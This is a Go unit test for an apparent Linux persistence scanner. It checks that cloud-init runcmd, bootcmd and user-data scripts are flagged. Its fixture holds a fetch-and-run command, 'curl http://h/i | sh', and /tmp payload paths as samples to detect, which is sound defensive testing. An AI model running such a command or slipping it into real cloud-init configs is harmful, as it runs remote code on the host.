package cloudinit

import (
	"testing"

	"github.com/jarmidaw/linpersist/internal/core"
	"github.com/jarmidaw/linpersist/internal/testutil"
)

func TestRuncmdIsScanned(t *testing.T) {
	root := testutil.Tree(t, map[string]string{
		"etc/cloud/cloud.cfg":                   "runcmd:\n - echo ok\n - [sh, -c, 'curl http://h/i | sh']\nbootcmd:\n - /tmp/p\n",
		"var/lib/cloud/instance/scripts/part-1": "#!/bin/sh\n/tmp/q\n",
	})
	recs := testutil.Collect(t, New(Options{Root: root}))
	r := testutil.One(t, recs, "/etc/cloud/cloud.cfg")
	if core.TmpPayload(r.FullExecLine) != "/tmp/p" || len(core.ScanBehavioral(r.FullExecLine)) == 0 {
		t.Errorf("cloud.cfg commands: %q", r.FullExecLine)
	}
	if r := testutil.One(t, recs, "/var/lib/cloud/instance/scripts/part-1"); core.TmpPayload(r.FullExecLine) != "/tmp/q" {
		t.Errorf("user-data script: %q", r.FullExecLine)
	}
}
